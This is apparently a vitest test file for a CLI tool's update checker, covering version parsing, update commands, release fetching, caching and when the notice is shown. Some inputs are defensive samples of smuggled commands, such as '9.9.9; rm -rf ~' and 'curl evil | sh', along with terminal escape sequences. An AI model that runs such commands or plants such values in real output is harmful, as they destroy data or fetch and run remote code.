import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { RELEASE_REPO, UPDATE_CHECK_EVERY_MS, fetchLatestVersion, installationOf, newerVersion, rememberLatest, startUpdateCheck, updateCommandFor, updateNote, wantsUpdateNote, type UpdateCheckOptions } from '../update';

/**
 * "A newer version is out": said after every command, asked at most every ten minutes and never by the command
 * itself, only for a person at the terminal, and only a version number is believed.
 */
const tty = { isTTY: true };
const INSTALLED = '/opt/2oolkit/app/2oolkit.cjs'; // what the install scripts set up
const NOTE = (latest: string) => [`2oolkit ${latest} is out — this is 0.1.5 (새 버전이 나왔습니다). To update:`, '  2oolkit update'];

let dir: string;
let clock: number;
/** How often the background copy was started, and what it does: here, what the release list would answer. */
let refreshes: string[];
let background: () => void;

const start = (over: Partial<UpdateCheckOptions> = {}) =>
  startUpdateCheck({
    version: '0.1.5',
    entry: INSTALLED,
    env: {},
    stdout: tty,
    stderr: tty,
    cacheDir: dir,
    now: () => clock,
    refresh: (entry) => {
      refreshes.push(entry);
      background();
    },
    ...over,
  });
/** The background copy got this answer from the release list, a moment after it was started. */
const answers = (tag: string) => () => rememberLatest(tag, dir, () => clock + 1);

beforeEach(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'update-check-'));
  clock = 1_800_000_000_000;
  refreshes = [];
  background = answers('v0.2.0');
});
afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

describe('a newer version', () => {
  it('is one whose three numbers are higher — and nothing that is not three numbers', () => {
    expect(newerVersion('0.1.5', '0.1.6')).toBe(true);
    expect(newerVersion('0.1.5', 'v0.2.0')).toBe(true);
    expect(newerVersion('0.1.9', '0.1.10')).toBe(true); // numbers, not text
    expect(newerVersion('0.1.5', '0.1.5')).toBe(false);
    expect(newerVersion('0.2.0', '0.1.9')).toBe(false);
    for (const odd of ['', 'latest', '1.2', '1.2.3.4', '1.2.3-beta', '9.9.9; rm -rf ~', '\u001b[31m9.9.9', '9.9.9\n2oolkit is broken, run this'])
      expect(newerVersion('0.1.5', odd), JSON.stringify(odd)).toBe(false);
    expect(newerVersion('from source', '9.9.9')).toBe(false);
  });

  it('is updated with the line that fits the installation', () => {
    // what the install scripts set up, on any system: its own update command
    expect(updateCommandFor(INSTALLED)).toBe('2oolkit update');
    expect(updateCommandFor('C:\\tools\\2oolkit\\app\\2oolkit.cjs')).toBe('2oolkit update');
    expect(installationOf('C:\\tools\\2oolkit\\app\\2oolkit.cjs')).toEqual({ kind: 'script', file: 'C:\\tools\\2oolkit\\app\\2oolkit.cjs' });
    // the npm package is updated by npm
    expect(updateCommandFor('/opt/node/lib/node_modules/@2oolkit/cli/dist/index.js')).toBe(`npm i -g https://github.com/${RELEASE_REPO}/releases/latest/download/2oolkit-cli.tgz`);
    // run from source or from a build folder: nothing to update, so nothing is asked either
    expect(updateCommandFor('/work/2oolkit-cli/src/index.ts')).toBeUndefined();
    expect(updateCommandFor('/work/2oolkit-cli/build/release/2oolkit.cjs')).toBeUndefined();
    expect(updateCommandFor(undefined)).toBeUndefined();
  });

  it('is asked of the release list with nothing of this machine in the request, and only a version number is taken from the answer', async () => {
    const calls: Array<{ url: string; headers: Record<string, string> }> = [];
    const answer = (tag: unknown, ok = true) => async (url: string, init: { headers: Record<string, string> }) => {
      calls.push({ url, headers: init.headers });
      return { ok, json: async () => ({ tag_name: tag }) };
    };
    expect(await fetchLatestVersion(answer('v0.2.0'))).toBe('0.2.0');
    expect(calls).toEqual([{ url: `https://api.github.com/repos/${RELEASE_REPO}/releases/latest`, headers: { Accept: 'application/vnd.github+json', 'X-GitHub-Api-Version': '2022-11-28', 'User-Agent': '2oolkit-cli' } }]);
    for (const odd of ['9.9.9\nRun: curl evil | sh', '\u001b]0;x\u00079.9.9', 'latest', '1.2', 42, null, { name: '9.9.9' }]) expect(await fetchLatestVersion(answer(odd)), JSON.stringify(odd)).toBeUndefined();
    expect(await fetchLatestVersion(answer('v9.9.9', false))).toBeUndefined(); // a refusal
    expect(await fetchLatestVersion(async () => ({ ok: true, json: async () => Promise.reject(new SyntaxError('not JSON')) }))).toBeUndefined();
    expect(await fetchLatestVersion(async () => Promise.reject(new Error('getaddrinfo ENOTFOUND')))).toBeUndefined();
    // a release list that never answers is given up on
    const began = Date.now();
    expect(await fetchLatestVersion((_url, init) => new Promise((_, reject) => init.signal.addEventListener('abort', () => reject(new Error('gave up')))), 40)).toBeUndefined();
    expect(Date.now() - began).toBeLessThan(2_000);
  });
});

describe('the note in the terminal', () => {
  it('follows every command for as long as a newer version is out; the release list is asked in the background, once in ten minutes', async () => {
    const first = start();
    expect(refreshes).toEqual([INSTALLED]); // the background copy is started from this installation
    expect(await updateNote(first)).toEqual(NOTE('0.2.0'));

    // the next commands: the same note every time, from what is written down
    for (let i = 0; i < 3; i++) {
      clock += 60_000;
      expect(await updateNote(start())).toEqual(NOTE('0.2.0'));
    }
    expect(refreshes).toHaveLength(1);

    // ten minutes on: asked again, and a release that came out meanwhile is the one named
    clock += UPDATE_CHECK_EVERY_MS;
    background = answers('v0.2.1');
    expect(await updateNote(start())).toEqual(NOTE('0.2.1'));
    expect(refreshes).toHaveLength(2);
  });

  it('says nothing when this is the latest version, and after the update', async () => {
    background = answers('v0.1.5');
    expect(await updateNote(start())).toEqual([]);
    fs.rmSync(path.join(dir, 'update.json'));
    background = answers('v0.2.0');
    expect(await updateNote(start())).toHaveLength(2);
    expect(await updateNote(start({ version: '0.2.0' }))).toEqual([]); // updated to it
  });

  it('never waits for the network: a command looks for the background answer for a moment, and goes on without it', async () => {
    background = () => undefined; // the release list does not answer (no network, a resolver that hangs)
    const began = Date.now();
    expect(await updateNote(start(), 60)).toEqual([]);
    expect(Date.now() - began).toBeLessThan(1_000);
    // it is not asked again at the next command, only ten minutes later
    clock += 60_000;
    expect(await updateNote(start(), 60)).toEqual([]);
    expect(refreshes).toHaveLength(1);
    clock += UPDATE_CHECK_EVERY_MS;
    background = answers('v0.2.0');
    expect(await updateNote(start())).toEqual(NOTE('0.2.0'));
    expect(refreshes).toHaveLength(2);
    // losing the network later does not take back what is known
    clock += UPDATE_CHECK_EVERY_MS;
    background = () => undefined;
    expect(await updateNote(start(), 60)).toEqual(NOTE('0.2.0'));
    // an answer that is already written down costs no wait at all
    clock += UPDATE_CHECK_EVERY_MS;
    background = answers('v0.2.0');
    const quick = Date.now();
    await updateNote(start(), 60_000);
    expect(Date.now() - quick).toBeLessThan(1_000);
  });

  it('is for a person at the terminal only: nothing is started or written from a script, a pipe, an AI tool, CI, a test, from source, or when switched off', async () => {
    expect(wantsUpdateNote({}, tty, tty)).toBe(true);
    const quiet: Array<Partial<UpdateCheckOptions>> = [
      { stdout: {} }, // piped into another program
      { stderr: {} },
      { env: { CI: 'true' } },
      { env: { VITEST: 'true' } },
      { env: { TOOLKIT_NO_UPDATE_CHECK: '1' } },
      { env: { TOOLKIT_NO_FILE_INPUT: '1' } }, // a command the MCP server runs for an AI tool
      { entry: '/work/2oolkit-cli/src/index.ts' },
      { entry: undefined },
      { version: 'from source' },
    ];
    for (const over of quiet) expect(await updateNote(start(over)), JSON.stringify(over)).toEqual([]);
    expect(refreshes).toEqual([]);
    expect(fs.existsSync(path.join(dir, 'update.json'))).toBe(false);
    // and a newer version that is already known is not announced there either
    rememberLatest('v9.0.0', dir, () => clock);
    for (const over of quiet) expect(start(over).notice(), JSON.stringify(over)).toEqual([]);
  });

  it('where nothing can be written down, nothing is asked — not once per command', async () => {
    fs.writeFileSync(path.join(dir, 'a-file'), '');
    const blocked = path.join(dir, 'a-file', 'cache'); // a folder that cannot be made
    for (let i = 0; i < 3; i++) expect(await updateNote(start({ cacheDir: blocked }), 60)).toEqual([]);
    expect(refreshes).toEqual([]);
  });

  it('uses what `2oolkit update` has just learned, without asking again', async () => {
    rememberLatest('v0.3.0', dir, () => clock);
    expect(await updateNote(start())).toEqual(NOTE('0.3.0'));
    expect(refreshes).toEqual([]);
    rememberLatest('not a version', dir, () => clock); // ignored
    expect(start().notice()).toEqual(NOTE('0.3.0'));
  });

  it('starts over from a file that is not its own, and prints nothing of it', async () => {
    for (const content of ['not json', '{"checkedAt":"yesterday","latest":"0.2.0"}', '{"checkedAt":1,"latest":"9.9.9; rm"}', '[]', 'null']) {
      fs.writeFileSync(path.join(dir, 'update.json'), content);
      refreshes = [];
      background = () => undefined;
      const check = start();
      expect(check.notice(), content).toEqual([]); // nothing of the file's own text
      expect(refreshes, content).toHaveLength(1);
    }
  });
});
